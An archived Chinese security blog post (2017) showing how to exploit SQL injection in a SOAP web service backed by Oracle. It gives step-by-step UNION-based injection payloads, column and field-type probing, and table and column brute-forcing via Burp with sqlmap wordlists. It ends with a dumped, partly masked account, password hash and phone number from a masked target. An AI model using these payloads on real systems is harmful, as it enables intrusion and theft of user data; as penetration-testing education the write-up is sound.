---
title: 发现Web Services存在注入，无法用sqlmap怎么办？
author: c0ny1
blog_name: 回忆飘如雪
blog_url: https://gv7.me/
source_url: https://gv7.me/articles/2017/how-do-sql-inject-web-services
published_at: '2017-08-11'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- sql注入
summary: 如何对Web Services服务进行注入？我们都知道sqlmap等一些工具不能对web services服务进行注入，因为web services使用的是SOAP协议，与我们提传统的http协议有些差异。手工+工具结合的方法完成这次的漏洞利用。下面我们一个案例演示一下，如何利用burp+sqlmap字典进行注入web...
license: 版权归原作者所有
content_hash: sha256:56d4f671733454df349d5a8f0e006430213594491bd1e5aafd8b456d75b4bdb9
---

> **原文标题**：发现Web Services存在注入，无法用sqlmap怎么办？
> **作者 / 博客**：c0ny1（[回忆飘如雪](https://gv7.me/)）
> **原文链接**：<https://gv7.me/articles/2017/how-do-sql-inject-web-services>
> **发布日期**：2017-08-11 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

### 如何对Web Services服务进行注入？

我们都知道sqlmap等一些工具不能对web services服务进行注入，因为web services使用的是SOAP协议，与我们提传统的http协议有些差异。手工+工具结合的方法完成这次的漏洞利用。下面我们一个案例演示一下，如何利用burp+sqlmap字典进行注入web services。

访问以下地址:

```
http://www.xxx.com/services
```

![图1-web service的wdls列表](./images/01.webp)

## 0x01扫描

将列表中的的WSDL地址依次丢到AWVS的Web Services Scanner中进行扫描，发现存在sql注入

![图2-AWVS扫描结果](./images/02.webp)

## 0x02识别正常返回与异常返回

转到AWVS中的Web Services Editor中import刚才扫描的

### 正常返回（有数据）

![图3-正常返回（有数据）](./images/03.webp)

### 正常返回（无数据）

![图4-正常返回（无数据）](./images/04.webp)

### 异常返回

![图5-异常返回](./images/05.webp)

## 0x03判断数据库类型

由于一般的jsp应用基本都使用oracle数据库，我们优先判断是否是oracle数据库！

注入语句：

```
-1' or chr(123)||chr(123)=chr(123)||chr(123) --
-1' or (select count (*) from user_tables)>0 --
-1' or (select count (*) from dual)>0 --
```

发现他们都返回正常，说明为oracle数据库

![图6-是否为oracle](./images/06.webp)

## 0x04判断字段个数

使用 order by num语句来判断字段的个数。

根据以下注入语句的结果，可知字段个数为25

```
-1' or order by 25 --   /*返回正常*/
-1' or order by 26 --	/*返回异常*/
```

## 0x05确定每个字段类型

由于我们此时不知道每个字段的类型，所以先用null来代替。故注入语句构造如下：

```
-1' union select null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null from user_tables --
```

![图7](./images/07.webp)

判断方法如下：

```
-1' union select 1,null,null,... from user_tables -- /*返回正常，说明该字段为数字型*/
-1' union select '1',null,null,... from user_tables -- /*返回正常，说明该字段为字符型*/
```

使用以上方法测试每个字段，发现它们都是字符型

```
-1' union select '1','2','3','4','5','6','7','8','9','10','11','12','13','14','15','16','17','18','19','20','21','22','23','24','25' from user_tables --
```

![图8](./images/08.webp)

## 0x06爆破表名

由于这样的格式我们无法使用sqlmap进行注入。

思路：使用burp+sqlmap的tables字典，对下面语句的user_tables表名进行爆破。

设置AWVS的代理为burp suite的本机代理

![图9设置AWVS代理](./images/09.webp)

将数据包从AWVS的Web Servives Editor里送入burp suite的Intruder中

![图10发送数据包到burp suite](./images/10.webp)

选择sqlmap的txt目录下的表字典common-tables.txt，进行爆破。

![图11爆破表名](./images/11.webp)

爆破表名结果

![图12爆破表名结果](./images/12.webp)

## 0x07爆破字段名

爆破字段名，思路入爆破表名一致。语句是

```
-1' union select columns,'2','3','4','5','6','7','8','9','10','11','12','13','14','15','16','17','18','19','20','21','22','23','24','25' from  tbl_user --
```

注意：tbl_user为上一步骤爆破发现的表名,colums为使用burp加载sqlmap字段字典common-columns.txt进行爆破的地方。

![图13-爆破字段名](./images/13.webp)

设置过程与爆破表名类似不在细说，爆破结果结果如图所示。

![图14-爆破字段名结果](./images/14.webp)

## 0x08导出账号密码

综上最终注入语句为：

```
-1' union select user,password,mobile,'4','5','6','7','8','9','10','11','12','13','14','15','16','17','18','19','20','21','22','23','24','25' from  tbl_user --
```

![图15-注入得到账号密码](./images/15.webp)

```
账号：DT*****AP
密码：e10adc3949ba59abbe56e057f20f883e
电话：139*****887
```

## 参考文章

- [oracle数据库注入实战](http://blog.csdn.net/cclarence/article/details/49784595)
